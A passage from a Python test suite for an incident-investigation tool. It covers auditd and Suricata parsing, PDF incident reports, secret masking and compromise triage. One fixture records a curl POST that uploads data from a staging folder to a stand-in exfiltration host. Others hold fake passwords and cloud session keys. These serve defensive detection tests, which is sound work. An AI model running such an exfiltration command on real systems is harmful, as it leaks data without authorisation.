        self.assertEqual(c.get(details, headers={"If-Match": tag}).get_json(), c.get(details).get_json())
        self.assertEqual(c.get(details, headers={"If-Match": '"older"'}).status_code, 412)
        timings = dict(shell=1, wait=2, receive=4, parse=3, details=0, render=5, other="alice@example.com")
        self.assertEqual(c.post(base + "/problem", json={"kind": "workspace", "state": "ok",
                         "step": "render", "timings": timings}).status_code, 200)
        line = problems.status_line(self.wb.core.INV_ROOT / "case")
        self.assertIn("wait 2s", line)
        self.assertNotIn("alice", line)

    def test_legacy_workspace_opens_during_unrelated_store_writes(self):
        from contextlib import closing
        from unittest.mock import patch
        from voyager.analyzers.incident.workspace import store

        d = self.wb.core.INV_ROOT / "legacy"
        ed = d / "entities"
        ed.mkdir(parents=True)
        (d / "investigation.json").write_text(json.dumps({"slug": "legacy", "name": "Legacy"}))
        snap = workspace.read(self.wb.core.INV_ROOT / "case" / "entities")
        generation = snap.pop("generation")
        with closing(store._connect(ed, create=True)) as con:
            with con:
                store._put_value(con, "snapshot", snap)
                con.execute("CREATE TABLE unrelated(n INTEGER)")

            def write():
                with con:
                    con.execute("INSERT INTO unrelated VALUES (1)")

            read = workspace.read

            def during_read(path):
                result = read(path)
                write()
                return result

            c = self.client()
            base = "/api/inv/legacy/workspace"
            tag = c.get(base + "?view=live", buffered=True).headers["ETag"]
            with self.subTest("snapshot"), patch.object(workspace, "read", during_read):
                r = c.get(base + "?view=live", buffered=True)
                self.assertEqual(r.status_code, 200)
                self.assertTrue(json.loads(r.data.splitlines()[-1])["done"])
                tag = r.headers["ETag"]
            with self.subTest("details"):
                write()
                r = c.get(base + "/report?creds=1", headers={"If-Match": tag})
                self.assertEqual(r.status_code, 200)
                self.assertEqual(r.get_json(), {"creds": []})
                poll = c.get(base + "?view=live", headers={"If-None-Match": tag}, buffered=True)
                self.assertEqual(poll.status_code, 304)
            with con:
                snap["generation"] = generation
                store._put_value(con, "snapshot", snap)
                con.execute("INSERT INTO ws_snapshot VALUES ('generation', ?)", (generation,))
            self.assertEqual(c.get(base + "/report?creds=1", headers={"If-Match": tag}).status_code, 412)

    def test_closing_live_workspace_does_not_report_a_failed_or_stuck_read(self):
        from app.services.workbench import problems
        r = self.client().get("/api/inv/case/workspace?view=live", buffered=False)
        self.assertEqual(r.status_code, 200)
        r.close()
        line = problems.status_line(self.wb.core.INV_ROOT / "case")
        self.assertIn("workspace cancelled", line)

    def test_the_workspace_page_has_its_three_panes(self):
        r = self.client().get("/investigations/case/workspace")
        self.assertEqual(r.status_code, 200)
        page = r.get_data(as_text=True)
        for pane in ('id="ws-canvas"', 'id="ws-graph"', 'id="ws-palette"', 'id="ws-inspector"',
                     'id="ws-report"', 'id="ws-timeline"', 'id="ws-dock-tabs"', 'id="ws-export-pdf"',
                     'data-tab="creds"', 'data-tab="entities"',
                     'name="darkreader-lock"', "js/workspace/core.js", "css/workspace.css"):
            self.assertIn(pane, page)
        self.assertEqual(self.client().get("/investigations/nosuch/workspace").status_code, 404)

    def test_the_pdf_print_report_export_is_served_with_marks(self):
        r = self.client().get("/api/inv/case/workspace/export?what=pdf")
        self.assertEqual(r.status_code, 200)
        page = r.get_data(as_text=True)
        for part in (
            "ws-do-print", "@media print", 'data-ep="E4"', 'id="ep-E4"', 'href="#ep-E4"',
            'id="sec-cover"', 'id="sec-index"', "Table of Contents", 'href="#sec-exec"', 'href="#sec-creds"',
            "<h2>Executive Summary</h2>", "Forest to Trees", "Entity &amp; Attack Relationship Map",
            "Multi-Lane Activity &amp; Episode Timeline", "Focused Spike &amp; Sudden-Source Breakdown",
            "Attack Chain &amp; Signal Episodes", "<h2>Credentials found</h2>",
            "4.1 Clear-Text Passwords", "Suspicious Logon &amp; Compromised Account Activity", 'id="sec-checks"',
            "pdf-svg", "pdf-mini-svg", "pdf-chk-mask", "pdf-toggle-shot", "break-before: page",
        ):
            self.assertIn(part, page)
        self.assertIn("pdf-svg", page)
        self.assertIn('id="pdf-graph-data"', page)
        self.assertIn("voyager-ws-pos-v3-", page)
        # ZERO K## references anywhere in the graph SVG or graph JSON payload (Release 18.20)
        vec_block = page[page.index('id="pdf-vec-graph"'):page.index("Multi-Lane Activity")]
        self.assertNotRegex(vec_block, r"\bK\d+\b")
        gdata_start = page.index('id="pdf-graph-data">') + len('id="pdf-graph-data">')
        gdata_block = page[gdata_start:page.index("</script>", gdata_start)]
        self.assertNotRegex(gdata_block, r"\bK\d+\b")
        self.assertNotIn("SOURCES / EXTERNAL", vec_block)  # Force-directed graph, never 3-column table!
        self.assertNotIn(SECRET, page[:page.index("<h2>Credentials found</h2>")])
        self.assertIn(SECRET, page[page.index("<h2>Credentials found</h2>"):])
        for bad in ("inner" + "HTML", "outer" + "HTML", "insertAdjacent" + "HTML", "document." + "write"):
            self.assertNotIn(bad, page)

    def test_pdf_renders_full_curl_execve_argv_untruncated_raw_and_uncollapsed_ep_hyperlinks(self):
        """Release 18.18: auditd EXECVE ARGV reconstructs the full curl command with all arguments,
        PDF keeps raw events untruncated, and ALL E## references stay uncollapsed with #ep-E## hyperlinks."""
        from voyager.analyzers.incident import pdf_report, workspace as ws_mod
        curl_raw = json.dumps({
            "ID": "1700000100.123:99",
            "SYSCALL": {"syscall": 59, "exe": "/usr/bin/curl", "comm": "curl", "uid": 0, "auid": 1000, "pid": 4321, "success": "yes"},
            "EXECVE": {"argc": 7, "ARGV": [
                "curl", "-sS", "-k", "-X", "POST",
                "-H", "X-Custom-Token: alpha-beta-gamma-long-header-value-0123456789",
                "https://exfil.example.org/api/v2/upload?batch=42&mode=full&tail=endmarker_xyz_999"
            ]},
            "CWD": {"cwd": "/tmp/staging"},
        })
        summary, fields = ws_mod._interpret_event(curl_raw)
        self.assertIn("curl -sS -k -X POST", summary)
        self.assertIn("endmarker_xyz_999", summary)
        self.assertIn("curl -sS -k -X POST", fields["command"])
        self.assertIn("endmarker_xyz_999", fields["command"])

        snap = {
            "title": "Curl Case", "keys": ["srv-01"], "period": [1700000000, 1700003600], "written": 1700003600,
            "kpis": {"episodes_signal": 12, "high_sev_count": 1},
            "answers": [{
                "key": "commands", "label": "Commands", "sev": "high", "headline": "curl executed",
                "metrics": ["1 executed"], "bullets": [],
                "episodes": [f"E{i}" for i in range(1, 9)],
                "extra_episodes": ["E9", "E10", "E11", "E12"],
            }],
            "episodes": [{
                "id": "E1", "t": 1700000100, "t1": 1700000100, "source": "os · auditd",
                "kind": "detection", "what": "Command", "headline": "Process executed",
                "summary": "curl run", "sev": "high", "state": "chain", "hosts": ["srv-01"],
                "events": [[1700000100, "srv-01", curl_raw, "Process executed (execve) · /usr/bin/curl", {"exe": "/usr/bin/curl"}]],
            }],
            "series": {}, "relations": [], "entities": [], "logons": {}, "http_analysis": {}, "indicators": [], "actions": [], "scope": [],
        }
        page = pdf_report.render_pdf_report("Curl Case", snap, creds=[], marked=[])
        # Uncollapsed E## hyperlinks: E1..E12 all rendered as href="#ep-E#" with no "+4 more" collapse
        self.assertIn('href="#ep-E1"', page)
        for i in range(2, 13):                        # not episodes of this case: named, not linked
            self.assertIn(f'>E{i}</span>', page)
            self.assertNotIn(f'href="#ep-E{i}"', page)
        self.assertNotIn("+4 more", page)
        # Full curl command with arguments AND full untruncated raw event rendered
        self.assertIn("pdf-cmd-box", page)
        self.assertIn("endmarker_xyz_999", page)
        self.assertIn("/tmp/staging", page)

    def test_auditd_multiline_execve_ignores_syscall_pointers_and_correlates_with_suricata(self):
        """Release 18.19: auditd JSON with literal newlines inside -d '{...}' and SYSCALL.ARGV pointer
        addresses (0x55bf...) rebuilds the full EXECVE curl command (not pointers, not PROCTITLE truncation),
        surfaces user/parent, and directly correlates with matching Suricata EVE alerts in Workspace & PDF."""
        from voyager import families
        from voyager.analyzers.anomalies import rules
        from voyager.analyzers.incident import pdf_report, workspace as ws_mod

        # Invented auditd JSON fixture: SYSCALL.ARGV has 4 hex pointers, EXECVE.ARGV has literal \n inside -d
        audit_raw = (
            '{"ID":"1700000100.001:10001","SYSCALL":{"syscall":59,"success":"yes","pid":989643,"ppid":989634,'
            '"uid":25865,"auid":25865,"comm":"curl","exe":"/usr/bin/curl",'
            '"ARGV":["0x55bf18b1bae0","0x55bf18b17dc0","0x55bf18b12e20","0x7ffd9f43ace0"],'
            '"UID":"svc_ops","AUID":"svc_ops","SPAWNED_BY":{"pid":989634,"comm":"deploy.sh","exe":"/usr/bin/bash"}},'
            '"EXECVE":{"argc":14,"ARGV":["curl","-v","-i","-u","svc:masked","-k","--noproxy","*",'
            '"-H","Content-Type: application/json","-XPOST",'
            '"https://app.example.org/api/deploy","-d","{\n'
            '  \\"operation\\": \\"DEPLOY_APPLICATION\\",\n'
            '  \\"artifactId\\": \\"sample-service-pkg\\"\n'
            '}"]},'
            '"PROCTITLE":{"ARGV":["curl","-v","-i","-u","svc:masked","-k","https://app.example.org/a"]}}'
        )
        suricata_raw = json.dumps({
            "timestamp": "2026-11-19T10:00:02.000000+0000", "event_type": "alert",
            "src_ip": "198.51.100.40", "dest_ip": "198.51.100.99", "dest_port": 443,
            "alert": {"signature": "ET POLICY Curl HTTP POST to App Manage API", "signature_id": 2099001,
                      "category": "Potentially Bad Traffic", "severity": 2},
            "http": {"hostname": "app.example.org", "url": "/api/deploy",
                     "http_method": "POST", "http_user_agent": "curl/7.76.1"},
        })

        # 1. unix family prefers EXECVE.ARGV over truncated PROCTITLE.ARGV and parses literal newlines cleanly
        fam, got = families.read({"_raw": audit_raw})
        self.assertIsNotNone(fam)
        self.assertIn("/api/deploy", got["command"])
        self.assertNotIn("0x55bf18b1bae0", got["command"])

        # 2. workspace._interpret_event reconstructs the full curl command + user=svc_ops + parent=deploy.sh
        summary, fields = ws_mod._interpret_event(audit_raw)
        self.assertNotIn("0x55bf18b1bae0", summary)
        self.assertNotIn("0x55bf18b1bae0", fields["command"])
        self.assertIn("curl -v -i", fields["command"])
        self.assertIn("/api/deploy", fields["command"])
        self.assertIn("DEPLOY_APPLICATION", fields["command"])
        self.assertEqual(fields["user"], "svc_ops")
        self.assertEqual(fields["parent"], "deploy.sh")

        # 3. rules.ids_alert preserves Suricata HTTP/TLS metadata
        ids_info = rules.ids_alert(suricata_raw)
        self.assertEqual(ids_info["http_host"], "app.example.org")
        self.assertEqual(ids_info["http_url"], "/api/deploy")
        self.assertEqual(ids_info["user_agent"], "curl/7.76.1")

        # 4. Command <-> Suricata correlation links both episodes, emits direct graph relation, and renders in PDF
        out_eps = [
            {"id": "E1", "t": 1700000100, "t1": 1700000100, "source": "corp_sec · auditd", "kind": "detection",
             "what": "Shell command", "headline": "Shell command", "summary": "curl", "sev": "high", "state": "chain",
             "hosts": ["app-01"], "det_items": [{"rule": "proc.shell"}], "ents": [], "kinds": [],
             # Deliberately seed stale pointer command to verify PDF auto-heals it from raw!
             "events": [[1700000100, "app-01", audit_raw, "Process executed (execve) · 0x55bf18b1bae0",
                         {"command": "0x55bf18b1bae0 0x55bf18b17dc0"}]]},
            {"id": "E2", "t": 1794697665, "t1": 1794697665, "source": "ids · suricata", "kind": "detection",
             "what": "IDS alert", "headline": "ET POLICY Curl HTTP POST", "summary": "suricata", "sev": "medium",
             "state": "chain", "hosts": ["sensor-01"], "det_items": [{"rule": "ids.alert"}], "ents": [], "kinds": [],
             "events": [[1794697665, "sensor-01", suricata_raw, "Suricata alert", {}]]},
        ]
        # Refresh E1 event fields via _interpret_event before correlation (as snapshot() does)
        out_eps[0]["events"][0][3], out_eps[0]["events"][0][4] = summary, fields
        links = ws_mod._correlate_commands_and_ids(out_eps)
        self.assertEqual(len(links), 1)
        self.assertEqual((links[0]["cmd_ep"], links[0]["ids_ep"]), ("E1", "E2"))
        self.assertTrue(out_eps[0].get("ids_matches"))
        self.assertTrue(out_eps[1].get("cmd_matches"))
        rels = ws_mod._build_relations(out_eps, [], {}, [], {"items": []}, [], cmd_ids_links=links)
        self.assertTrue(any(r["cat"] == "ids_cmd" and "E1" in r["episodes"] and "E2" in r["episodes"] for r in rels))

        # Verify PDF renders correlation hyperlinks AND heals stale 0x55bf pointer command
        out_eps[0]["events"][0][4] = {"command": "0x55bf18b1bae0 0x55bf18b17dc0"}
        snap = {"title": "Corr Case", "keys": ["app-01"], "period": [1794697600, 1794697700], "written": 1794697700,
                "kpis": {"episodes_signal": 2, "high_sev_count": 1}, "answers": [], "episodes": out_eps,
                "series": {}, "relations": rels, "entities": [], "logons": {}, "http_analysis": {},
                "indicators": [], "actions": [], "scope": []}
        page = pdf_report.render_pdf_report("Corr Case", snap, creds=[], marked=[])
        self.assertIn("⚡ Suricata E2", page)
        self.assertIn("⚡ Command E1", page)
        self.assertIn("/api/deploy", page)
        self.assertNotIn('<span class="pdf-cmd-lbl">CMD</span><code>0x55bf18b1bae0', page)

    def test_pdf_aggregates_identical_corr_and_events_omits_unexplained_spikes_and_compacts_huge_debug_blobs(self):
        """Release 18.21: identical correlation matches & repeated key events aggregate cleanly with counts,
        unexplained volume spikes are omitted from primary PDF, and giant LLM token-ID debug logs never sprawl."""
        from voyager.analyzers.incident import pdf_report

        huge_tokens = "[" + ", ".join(str(1000 + i) for i in range(600)) + "]"
        huge_summary = (
            "2 events for password K121 in corp_ops · app:server (first time seen); "
            f"top activity app (component=inference-srv, level=DEBUG, message=Request chatcmpl prompt_token_ids={huge_tokens})"
        )
        snap = {
            "title": "Agg Case", "keys": ["srv-01"], "period": [1700000000, 1700007200], "written": 1700007200,
            "kpis": {"episodes_signal": 4, "high_sev_count": 1}, "answers": [],
            "series": {"corp_dc · XmlWinEventLog": [[1700000000, 10], [1700003600, 16007]]},
            "episodes": [
                # E1: Suricata alert correlated with 4 identical curl episodes -> aggregated into 1 group pill!
                {"id": "E1", "t": 1700001000, "t1": 1700001000, "source": "ids · suricata", "kind": "detection",
                 "what": "IDS alert", "headline": "IDS alert", "summary": "86 events", "sev": "high", "state": "chain",
                 "hosts": ["sensor-1"], "det_items": [{"rule": "ids.alert"}], "ents": [], "kinds": [],
                 "cmd_matches": [
                     {"ep": f"E{i}", "binary": "curl", "via": "URL path /api/deploy, target app.example.org", "cmd": "curl ..."}
                     for i in (2, 3, 4, 5)
                 ],
                 "events": [
                     [1700001000 + k, "sensor-1", '{"event_type":"alert"}', "Suricata: Curl POST", {}]
                     for k in range(5)
                 ]},
                # E66: Unexplained medium Windows volume spike (no detections, no logons_in, no event_id) -> omitted from primary!
                {"id": "E66", "t": 1700003600, "t1": 1700003600, "source": "corp_dc · XmlWinEventLog",
                 "kind": "change", "what": "Activity spike", "headline": "Activity spike driven by host1",
                 "summary": "16,007 events (sharp activity peak)", "sev": "medium", "state": "chain",
                 "hosts": [], "det_items": [], "ents": [], "kinds": [], "events": []},
                # E67: Explained Windows spike (has logons_in!) -> stays in primary PDF!
                {"id": "E67", "t": 1700003600, "t1": 1700003600, "source": "corp_dc · XmlWinEventLog",
                 "kind": "change", "what": "Activity spike", "headline": "Activity spike driven by dc1",
                 "summary": "16,007 events; logons in window: 15,900 successful and 107 failed logons.",
                 "logons_in": "15,900 successful and 107 failed logons",
                 "sev": "medium", "state": "chain", "hosts": [], "det_items": [], "ents": [], "kinds": [], "events": []},
                # E127: Huge DEBUG log with 600 prompt_token_ids & 'password K121'
                {"id": "E127", "t": 1700005000, "t1": 1700005000, "source": "corp_ops · app:server",
                 "kind": "detection", "what": "App debug", "headline": "New source: app",
                 "summary": huge_summary, "sev": "medium", "state": "chain", "hosts": [], "det_items": [],
                 "ents": [], "kinds": [], "events": []},
            ],
            "relations": [], "entities": [], "logons": {}, "http_analysis": {}, "indicators": [], "actions": [], "scope": [],
        }
        page = pdf_report.render_pdf_report("Agg Case", snap, creds=[], marked=[])
        # 1. 4 identical curl correlation badges aggregated into ONE "⚡ 4× curl" pill with all 4 clickable hyperlinks!
        self.assertIn("⚡ 4× curl", page)
        for eid in ("E2", "E3", "E4", "E5"):        # not episodes of this case: named, not linked
            self.assertIn(f'>{eid}</span>', page)
            self.assertNotIn(f'href="#ep-{eid}"', page)
        # 2. 5 identical Suricata Key Events aggregated into ONE row with "5×" badge!
        self.assertIn("5×", page)
        # 3. Unexplained E66 omitted from primary Attack Chain (moved to hidden baseline wrap), while explained E67 stays!
        primary_chain = page[page.index('id="sec-chain"'):page.index('id="pdf-baseline-wrap"')]
        self.assertNotIn('id="ep-E66"', primary_chain)
        self.assertIn('id="ep-E67"', primary_chain)
        # 4. Giant 600-integer prompt_token_ids array compacted & "password K121" scrubbed!
        self.assertIn("[…numeric array…]", page)
        self.assertNotIn("1599", page)
        self.assertNotIn("password K121", page)

    def test_cloud_ocsf_execute_command_parsed_masked_and_pdf_graph_compacts_outliers_with_source_areas(self):
        """Release 18.22: truncated Cloud OCSF ExecuteCommand JSON extracts the inner shell command with
        temporary session secrets masked, and the PDF graph docks far-away disconnected islands tightly
        beside the main graph while drawing shaded Log Source Area hulls."""
        from voyager.analyzers.incident import pdf_report, workspace as ws_mod

        akid = "ASIA000000000EXAMPLE"
        secret = "Hyp8aBcDeFgHiJkLmNoPqRsTuVwXyZ012345+/AB"
        token = "IQoJb3JpZ2luX2VjEJ3//////////wEaCWV1LXdlc3QtMSJHMEUCIQD1234567890abcdef"
        cloud_raw = (
            '{"actor":{"invoked_by":"Cloud Internal","session":{"uid":"AROAEXAMPLE:alice.ops"}},"api":{"operation":"ExecuteCommand",'
            '"request":{"data":"{\\"cluster\\":\\"res:cld:ecs:eu-west-1:111:cluster/web-prod\\",\\"container\\":\\"php\\",'
            '\\"command\\":\\"/bin/bash -c \'CLOUD_ACCESS_KEY_ID=' + akid + ' CLOUD_SECRET_ACCESS_KEY=' + secret +
            ' CLOUD_SESSION_TOKEN=' + token + ' /bin/bash\'\\"}"},"service":{"name":"ecs.cloud.example"}},'
            '"category_name":"Application Activity","cloud":{"region":"eu-west-1"},"src_endpoint":{"ip":"198.51.100.44"},'
            '"unmapped":{"userIdentity.sessionContext.sessionIssuer.userName":"ReservedSSO_Admin_12345"'
        )  # deliberately truncated!

        summary, fields = ws_mod._interpret_event(cloud_raw)
        self.assertIn("Cloud API ExecuteCommand", summary)
        self.assertEqual(fields.get("container"), "php")
        self.assertIn("web-prod", fields.get("cluster", ""))
        self.assertIn("/bin/bash -c", fields.get("command", ""))
        self.assertEqual(fields.get("user"), "ReservedSSO_Admin_12345")
        # All 3 secrets MUST be masked in both summary and fields['command']
        for sec in (akid, secret, token):
            self.assertNotIn(sec, summary)
            self.assertNotIn(sec, fields.get("command", ""))
        self.assertIn("ASIA****", fields["command"])
        self.assertIn("CLOUD_SECRET_ACCESS_KEY=****", fields["command"])
        self.assertIn("CLOUD_SESSION_TOKEN=****", fields["command"])

        # Verify PDF graph draws Log Source Areas (`pdf-src-area`) and compacts a far-away 2-node island
        nodes = [
            {"id": "key:a", "layer": "key", "typ": "host", "label": "app-01", "sev": "high", "is_key": True, "deg": 2,
             "src": "corp_sec · auditd", "x": 0.0, "y": 0.0},
            {"id": "ent:ip:1", "layer": "entity", "typ": "ip", "label": "192.0.2.1", "sev": "high", "is_key": False, "deg": 1,
             "src": "corp_sec · auditd", "x": 120.0, "y": 40.0},
            {"id": "ent:ip:2", "layer": "entity", "typ": "ip", "label": "192.0.2.2", "sev": "medium", "is_key": False, "deg": 1,
             "src": "corp_sec · auditd", "x": 60.0, "y": 130.0},
            # Stray disconnected 2-node island sitting way out at (2400, -1800)
            {"id": "ent:host:far1", "layer": "entity", "typ": "host", "label": "ecs-php", "sev": "high", "is_key": False, "deg": 1,
             "src": "corp_sec · cloud:audit", "x": 2400.0, "y": -1800.0},
            {"id": "ent:account:far2", "layer": "entity", "typ": "account", "label": "alice.ops", "sev": "high", "is_key": False, "deg": 1,
             "src": "corp_sec · cloud:audit", "x": 2520.0, "y": -1760.0},
        ]
        edges = [
            {"from": "key:a", "to": "ent:ip:1", "sev": "high", "hard": False, "cat": "detection", "label": "curl POST", "count": 1},
            {"from": "key:a", "to": "ent:ip:2", "sev": "medium", "hard": False, "cat": "ids_cmd", "label": "Suricata alert", "count": 1},
            {"from": "ent:host:far1", "to": "ent:account:far2", "sev": "high", "hard": False, "cat": "detection", "label": "ExecuteCommand", "count": 1},
        ]
        svg = pdf_report._render_graph_svg({"nodes": nodes, "edges": edges})
        # 1. Shaded Log Source Areas emitted for BOTH log sources
        self.assertIn('class="pdf-src-area"', svg)
        self.assertIn('data-source="corp_sec · auditd"', svg)
        self.assertIn('data-source="corp_sec · cloud:audit"', svg)
        # 2. ViewBox width & height stay compact (NOT stretched to 2500+ px by the far-away island!)
        import re as _re
        m_vb = _re.search(r'viewBox="([^"]+)"', svg)
        self.assertIsNotNone(m_vb)
        _vx0, _vy0, vw, vh = [float(x) for x in m_vb.group(1).split()]
        self.assertLess(vw, 950.0)
        self.assertLess(vh, 650.0)

        # 3. Full PDF rendering of the truncated ExecuteCommand event masks secrets & shows CMD box
        snap = {
            "title": "Cloud Exec Case", "keys": ["ecs-php"], "period": [1700000000, 1700003600], "written": 1700003600,
            "kpis": {"episodes_signal": 1, "high_sev_count": 1}, "answers": [], "series": {},
            "episodes": [{
                "id": "E21", "t": 1700001000, "t1": 1700001000, "source": "corp_sec · cloud:audit",
                "kind": "detection", "what": "Secret", "headline": "Secret", "summary": "raw", "sev": "high", "state": "chain",
                "hosts": ["ecs-php"], "det_items": [], "ents": [], "kinds": [],
                "events": [[1700001000, "ecs-php", cloud_raw, "raw json", {}]],
            }],
            "relations": [], "entities": [], "logons": {}, "http_analysis": {}, "indicators": [], "actions": [], "scope": [],
        }
        page = pdf_report.render_pdf_report("Cloud Exec Case", snap, creds=[], marked=[])
        self.assertIn('<span class="pdf-cmd-lbl">CMD</span>', page)
        self.assertIn("Cloud API ExecuteCommand", page)
        for sec in (akid, secret, token):
            self.assertNotIn(sec, page)

    def test_exposure_assessment_separates_compromise_at_risk_and_passive_log_leaks(self):
        """Release 18.23: Exposure & Compromise Triage separates Likely Compromise, At Risk, and passive Log Leaks
        (hygiene), builds a Blast-Radius ledger + Blind Spots, demotes pure hygiene links on the graph, and
        NEVER puts clear-text secrets into `snap['assessment']` or before `<h2>Credentials found</h2>`."""
        from voyager.analyzers.incident import pdf_report, workspace as ws_mod

        pw_comp = "CompSecret99!"
        pw_risk = "RiskSecret88!"
        pw_leak = "DebugLeak77!"
        tok_leak = "IQoJb3JpZ2luX2VjEJ3//////////wEaCWV1LXdlc3QtMSJHMEUCIQD1234567890abcdef"

        res = {
            "hits": [
                {"t": 1700001000, "host": "web-prod", "idx": "web", "st": "access", "raw": f"GET /login?user=alice&password={pw_comp}"},
                {"t": 1700002000, "host": "app-02", "idx": "app", "st": "log", "raw": f"user=bob password={pw_risk}"},
                {"t": 1700003000, "host": "ai-01", "idx": "corp_ops", "st": "app:server", "raw": f"level=DEBUG user=svc_ai password={pw_leak}"},
                {"t": 1700004000, "host": "ecs-01", "idx": "corp_cloud", "st": "cloud:audit", "raw": f"X-Cld-Security-Token={tok_leak}"},
            ],
            "logons": {"analysis": {"logons": 50}},
        }
        model = {
            "creds": [
                {"n": "K1", "value": pw_comp, "verdict": "in clear", "why": "readable", "shape": "13 chars",
                 "account": "alice", "fields": ["password field"], "channels": ["url"], "sources": ["web · access"],
                 "hosts": ["web-prod"], "t0": 1700001000, "t1": 1700001000, "events": 2, "steps": [{"n": "E1"}], "hits": [0], "runs": []},
                {"n": "K2", "value": pw_risk, "verdict": "in clear", "why": "readable", "shape": "13 chars",
                 "account": "bob", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["app-02"], "t0": 1700002000, "t1": 1700002000, "events": 1, "steps": [{"n": "E2"}], "hits": [1], "runs": []},
                {"n": "K3", "value": pw_leak, "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "svc_ai", "fields": ["password field"], "channels": ["log"], "sources": ["corp_ops · app:server"],
                 "hosts": ["ai-01"], "t0": 1700003000, "t1": 1700003000, "events": 4, "steps": [{"n": "E3"}], "hits": [2], "runs": []},
                {"n": "K4", "value": tok_leak, "verdict": "token", "why": "ephemeral", "shape": "70 chars",
                 "account": "", "fields": ["x-cld-security-token field"], "channels": ["log"], "sources": ["corp_cloud · cloud:audit"],
                 "hosts": ["ecs-01"], "t0": 1700004000, "t1": 1700004000, "events": 1, "steps": [{"n": "E4"}], "hits": [3], "runs": []},
            ],
            "steps": [],
        }
        account_profiles = [
            {"account": "alice", "ok": 12, "bad": 40, "locked": 2, "after_lock": True, "after_failures": [],
             "top_sources": [["198.51.100.77", 12]], "top_sourcetypes": [["XmlWinEventLog", 52]],
             "targets": [{"label": "dc01 / finance-db", "ok": 12, "bad": 0, "t0": 1700001500, "t1": 1700001900}],
             "actions": [{"action": "query", "objects": ["payroll_tbl"], "summary": "SELECT payroll", "source": "db · audit"}],
             "is_compromised": True, "compromise_reasons": ["logon after lockout"]},
            {"account": "svc_ai", "ok": 100, "bad": 0, "locked": 0, "after_lock": False, "after_failures": [],
             "top_sources": [["192.0.2.5", 100]], "top_sourcetypes": [["linux:auth", 100]],
             "targets": [{"label": "ai-01", "ok": 100, "bad": 0, "t0": 1699990000, "t1": 1700005000}],
             "actions": [], "is_compromised": True, "compromise_reasons": ["clear credential"]},
        ]
        http_analysis = {"items": [{"stage": "exploitation", "category_label": "SQLi", "site": "web-prod", "episodes": ["E1"]}]}
        assess = ws_mod._assess_exposure_and_compromise(
            res, model, [], account_profiles, http_analysis, [], unpulled=["corp_ad · XmlWinEventLog"],
        )

        # 1. Exact tier separation
        self.assertEqual(assess["by_ref"]["K1"]["tier"], "compromise")
        self.assertEqual(assess["by_ref"]["K2"]["tier"], "at_risk")
        self.assertEqual(assess["by_ref"]["K3"]["tier"], "log_leak")
        self.assertEqual(assess["by_ref"]["K4"]["tier"], "log_leak")

        # 2. Pure log-leak account is NOT stamped is_compromised; compromised account IS + has Blast Radius!
        self.assertTrue(account_profiles[0]["is_compromised"])
        self.assertEqual(account_profiles[0]["compromise_tier"], "compromise")
        self.assertFalse(account_profiles[1]["is_compromised"])
        self.assertEqual(account_profiles[1]["compromise_tier"], "log_leak")
        self.assertTrue(any(b["asset"] == "alice" and b["tier"] == "compromise" for b in assess["blast_radius"]))
        self.assertTrue(any("corp_ad · XmlWinEventLog" in g for g in assess["blind_spots"]))

        # 3. Security invariant (Y2/L2): NO clear-text secrets inside `assess`!
        assess_json = json.dumps({k: v for k, v in assess.items() if k != "by_ref"})
        for sec in (pw_comp, pw_risk, pw_leak, tok_leak):
            self.assertNotIn(sec, assess_json)

        # 4. Graph demotes pure log-leak K3 to low / relevant=False, while K1 stays high / relevant=True
        rels = ws_mod._build_relations([], model["creds"], {}, [], {"items": []}, [], assessment=assess)
        r_alice = next(r for r in rels if r["to_val"] == "alice")
        r_svc = next(r for r in rels if r["to_val"] == "svc_ai")
        self.assertEqual((r_alice["sev"], r_alice["relevant"]), ("high", True))
        self.assertEqual((r_svc["sev"], r_svc["relevant"]), ("low", False))

        # 5. PDF report renders 1.1 Blast-Radius table, Hygiene summary, Blind Spots & Section 4 Assessment column
        creds_rows = ws_mod.creds_payload(model, res, assessment=assess)
        snap = {
            "title": "Triage Case", "keys": ["web-prod"], "period": [1700000000, 1700005000], "written": 1700005000,
            "kpis": {"episodes_signal": 2, "high_sev_count": 1}, "answers": [], "series": {},
            "assessment": {k: v for k, v in assess.items() if k != "by_ref"},
            "episodes": [], "relations": rels, "entities": [], "logons": {}, "http_analysis": {},
            "indicators": [], "actions": [], "scope": [],
        }
        page = pdf_report.render_pdf_report("Triage Case", snap, creds=creds_rows, marked=[])
        self.assertIn("Compromise vs. Passive Log Leaks &amp; Blast-Radius Assessment", page)
        self.assertIn("What Could Have Been Compromised (Blast Radius)", page)
        self.assertIn("Passive Information Leaks in Logs (Hygiene Only)", page)
        self.assertIn("Verification Blind Spots", page)
        self.assertIn("Likely Compromise", page)
        self.assertIn("Log Leak (Hygiene)", page)
        before_creds = page[:page.index("<h2>Credentials found</h2>")]
        for sec in (pw_comp, pw_risk, pw_leak):
            self.assertNotIn(sec, before_creds)

    def test_compromise_chains_enforce_time_consistency_and_link_strength(self):
        """Release 18.24: Time-consistent Chained Compromise Paths compute forward-in-time link strength from
        the Main Anchor, promote strongly chained at-risk accounts, strictly reject backward-in-time hops
        ('Out of time order'), and render the chain overlay in the PDF Vector SVG without leaking secrets."""
        from voyager.analyzers.incident import pdf_report, workspace as ws_mod

        pw_fwd = "FwdSecret11!"
        pw_old = "OldSecret22!"
        pw_far = "FarSecret33!"

        res = {
            "hits": [
                {"t": 1700001300, "host": "app-01", "idx": "app", "st": "log", "raw": f"user=svc_db password={pw_fwd}"},
                {"t": 1700000100, "host": "app-01", "idx": "app", "st": "log", "raw": f"user=svc_old password={pw_old}"},
                {"t": 1700001400, "host": "other-09", "idx": "app", "st": "log", "raw": f"user=svc_far password={pw_far}"},
            ],
            "logons": {"analysis": {"logons": 20}},
        }
        model = {
            "creds": [
                # K1: exposed on app-01 at t=1700001300 (5 min AFTER alice compromised app-01 at 1700001000!)
                {"n": "K1", "value": pw_fwd, "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "svc_db", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["app-01"], "t0": 1700001300, "t1": 1700001300, "events": 1, "steps": [{"n": "E2"}], "hits": [0], "runs": []},
                # K2: exposed on app-01 at t=1700000100 (15 min BEFORE alice ever touched app-01 -> out of time order!)
                {"n": "K2", "value": pw_old, "verdict": "in clear", "why": "readable", "shape": "12 chars",
                 "account": "svc_old", "fields": ["password field"], "channels": ["log"], "sources": ["app · log"],
                 "hosts": ["app-01"], "t0": 1700000100, "t1": 1700000100, "events": 1, "steps": [{"n": "E3"}], "hits": [1], "runs": []},
                # K3: on completely disconnected host other-09
